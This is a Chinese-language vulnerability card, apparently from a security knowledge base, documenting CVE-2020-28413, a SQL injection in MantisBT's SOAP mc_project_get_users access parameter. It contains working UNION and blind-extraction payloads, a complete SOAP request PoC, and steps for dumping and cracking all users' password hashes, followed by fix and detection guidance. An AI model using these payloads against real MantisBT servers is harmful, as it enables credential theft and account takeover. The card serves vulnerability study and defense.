---
id: web-generic-sqli-mantisbt-soap-mc-project-get-users-access-union
title: MantisBT <= 2.24.3 SOAP mc_project_get_users 的 access 参数 SQL 注入：UNION 逐字符盲取全站用户口令哈希（CVE-2020-28413）
type: scenario
domain: web
path: web/generic/sqli
technique: mantisbt-soap-access-sqli-union-blind
aliases:
- CVE-2020-28413
- MantisBT SQL注入
- mc_project_get_users
- mantisconnect.php access 注入
- Mantis Bug Tracker 2.24.3 SQL Injection
tags:
- sqli
- soap
- php
- mantisbt
- union
- blind
- password-hash
- cve-2020-28413
cve:
- CVE-2020-28413
affected_versions: <= 2.24.3（原文：影响 2.24.3 及以下版本）
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V808
  verified_at: '2026-11-15T09:34:34+08:00'
  notes: 已对照原文与14张截图核对：SOAPAction 调用链、access 拼接进 project_get_all_user_rows、username 经 db_param 转义、UNION 四列/id 回显、用户数 -30、id/name 提取、哈希逐字符比较的命中/不命中响应均一致；已修正步骤5命中判定表述（命中 id=0，不命中返回首个有效用户行）。affected_versions 原文明确（2.24.3及以下）且已在卡内。原文未在本库复跑。
---

## 一句话结论

MantisBT（≤ 2.24.3）的 SOAP 接口 `mc_project_get_users` 把客户端传入的 `access` 参数直接拼进 `project_get_all_user_rows()` 的 SQL（`access_level >= {access}`），而该路径不经 `db_param()` 参数化；持有任意有效账号（含低权限）的攻击者可用 `UNION ALL SELECT` 构造四列结果，借助 SOAP 返回的 `id` 字段逐字符盲取全站用户的 `binary(password)` 哈希。

## 原理

- **入口**：`api/soap/mantisconnect.php` 注册了 `SoapServer` 并 `addFunction(SOAP_FUNCTIONS_ALL)`，按请求头 `SOAPAction` 调用 `mc_project_get_users($username, $password, $project_id, $access)`。
- **认证**：方法先用 `mci_check_login()` 校验用户名/口令，因此攻击需要一个有效账号；用户名最终经 `user_get_id_by_name()` 用 `db_param()` 参数化查询，`' OR '1'='1` 之类会被 `db_query()` 转义（原文在断点中确认了这一点——用户名不是注入点）。
- **注入点**：通过认证后 `$access` 传入 `project_get_all_user_rows($project_id, $access)`，函数内：
  - `$t_global_access_clause = '>= ' . $t_global_access_level;`
  - `$t_query = 'SELECT id, username, realname, access_level FROM {user} WHERE enabled = ' . db_param() . ' AND access_level ' . $t_global_access_clause;`
  - 只有 `enabled` 值走 `db_param()` 占位符；`$t_global_access_clause` 是原样字符串拼接，`access` 的内容直接进入 SQL 文本，故可注入。
- **为什么能回显数据**：`mc_project_get_users` 把查询结果逐行映射成 `AccountData` 数组，每行至少带 `id`（integer）；注入的 `UNION ALL SELECT` 只要返回与原查询相同的四列，就能把任意表达式塞进 `id` 列，通过 SOAP 响应里的 `<id xsi:type="xsd:integer">` 读出。
- **盲取手法**：用 `order by id asc limit 1` 让注入行排在首位；用 `concat(marker, ..., marker)` 把数值包在可识别的字符串里（如 `-30`），再从响应 XML 解析出值。字符比较用 `if(substring((select binary(password) from mantis_user_table where id=N),pos,1)='c','0','900000000000000000000')`：命中时注入行 `id` 为 0；不命中时该行是超大数，排序后响应仍返回首个有效用户行（如 `administrator`，id=1），从而逐位还原哈希。
- **认证模型弱点**：只校验“是不是有效用户”，不校验 `access` 的类型/权限范围；低权限账号即可通过 `UNION` 访问 `mantis_user_table` 中所有用户（含管理员）的密码哈希。

## 触发条件

- 目标运行 MantisBT ≤ 2.24.3，且 PHP SOAP 扩展启用（否则响应 `PHP SOAP extension is not enabled.`，需 `apt install php-soap` 并重启 Web 服务）。
- 攻击者持有任意有效账号（原文示例为 administrator/root，低权限账号同样可行；空口令/匿名不可用）。
- SOAP 接口 `api/soap/mantisconnect.php` 可访问，`SOAPAction` 指向 `mc_project_get_users`。
- 数据库为 MySQL（`concat/if/substring/binary` 语法与 `mantis_user_table` 表结构）。

## 利用步骤

1. 确认 SOAP 可用：POST 一个合法信封到 `/mantisbt/api/soap/mantisconnect.php`，若返回 `PHP SOAP extension is not enabled.` 说明目标缺依赖，换环境或放弃。
2. 用有效账号构造 `mc_project_get_users` 请求，`project_id` 任意（如 0），`access` 填注入载荷；`SOAPAction` 形如 `http://host/mantisbt/api/soap/mantisconnect.php"/mc_project_get_users"`。
3. 数用户：`access=0 union all select concat('-',(select count(*) from mantis_user_table),'0'),2,3,4 order by id asc limit 1`，响应 `<id>` 为 `-30` 表示 3 个用户。
4. 取每个用户 id/name：`0 union all select concat((SELECT id FROM mantis_user_table order by id asc limit 0,1),'0'),2,3,4 limit {i},1`，遍历 `i` 得到 `1 administrator`、`2 admin`、`3 user` 等；响应中 `<id>` 是 id 拼接 0，`<name>` 是用户名。
5. 爆破哈希：对每个 id 从位置 1 到 32（md5 长度）逐字符试 `0 union all select (select if(substring((select binary(password) from mantis_user_table where id=N),pos,1)='c','0','900000000000000000000')),2,3,4 order by id asc limit 1`；响应 `<id>` 为 0 即命中（不命中时返回首个有效用户行，如 id=1 administrator），记录字符后继续下一位。
6. 得到全部 32 位哈希后离线破解（如 MD5 直接查表），原文示例解出 administrator/admin/user 三个账号口令哈希。

## PoC

最小 SOAP 请求（`access` 为注入载荷，username/password 需替换为有效账号）：

```http
POST /mantisbt/api/soap/mantisconnect.php HTTP/1.1
Host: victim:10080
Content-Type: text/xml
SOAPAction: http://victim:10080/mantisbt/api/soap/mantisconnect.php"/mc_project_get_users"

<soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:man="http://futureware.biz/mantisconnect">
  <soapenv:Body>
    <man:mc_project_get_users soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
      <username xsi:type="xsd:string">administrator</username>
      <password xsi:type="xsd:string">root</password>
      <project_id xsi:type="xsd:integer">0</project_id>
      <access xsi:type="xsd:string">0 union all select concat('-',(select count(*) from mantis_user_table),'0'),2,3,4 order by id asc limit 1</access>
    </man:mc_project_get_users>
  </soapenv:Body>
</soapenv:Envelope>
```

响应中 `<id xsi:type="xsd:integer">-30</id>` 即用户数为 3。将 `access` 换成上文字符串提取/逐字符比较载荷即可继续读取。原文在 Mantis 2.18 + php-soap 环境复现成功并跑通完整 exp；本库未复跑。

## 变体与关联

- **盲注载体变体**：只要能构造返回四列的 `UNION`，`if()/case when`、报错函数、时间盲注均可替代字符比较；`id` 列不是唯一可观测字段，`name/email` 也能作为回显通道。
- **数据目标扩展**：除 `mantis_user_table.password` 外，同一注入点可读 `cookie_string`、邮箱等字段；也可枚举其他表（原文 exploit 仅演示用户哈希）。
- **实现细节**：原文 exp 用字符串切分 `integer`/`id` 解析 XML，属于快速脚本写法；实际利用直接用 XML 解析器更稳。
- **关联**：[[web-generic-sqli-asmx-soap-param-sqlmap-os-shell]]（SOAP WebService 参数注入的 sqlmap 利用）、[[web-java-framework-xfire-soap-parameter-sql-injection]]（SOAP 参数直拼 SQL 的同类模式）；同厂商历史漏洞 CVE-2017-7615 仅作为原文环境搭建参考，不在本卡范围。

## 检测与防御

- **修复**：把 `$p_access_level` 强制转为整数（`(int)`）后再拼接或改用 `db_param()` 参数化；审查所有把外部字符串拼进 SQL 的 `*_access_clause` 类逻辑。
- **升级**：受影响版本为 2.24.3 及以下，升级到已修复版本（以官方公告为准）。
- **接口治理**：SOAP API 默认暴露面大（`SOAP_FUNCTIONS_ALL`），不需要时关闭 `api/soap/`；限制其访问来源并对 `access、project_id、username、password` 做类型校验。
- **检测**：SOAP 请求 `access` 字段出现 `union`、`select`、`concat`、`substring`、`binary(`、`if(` 等关键字；同一账号短时间大量 `mc_project_get_users` 请求且 `access` 值变化；响应 XML 中 `<id>` 出现负数或超大整数。数据库日志中出现带 `UNION ALL SELECT` 的 `{user}` 查询。
- **账号安全**：此注入仅需低权限账号即可读取全站哈希，暴露后应立即轮换所有用户口令并审计 API 日志。
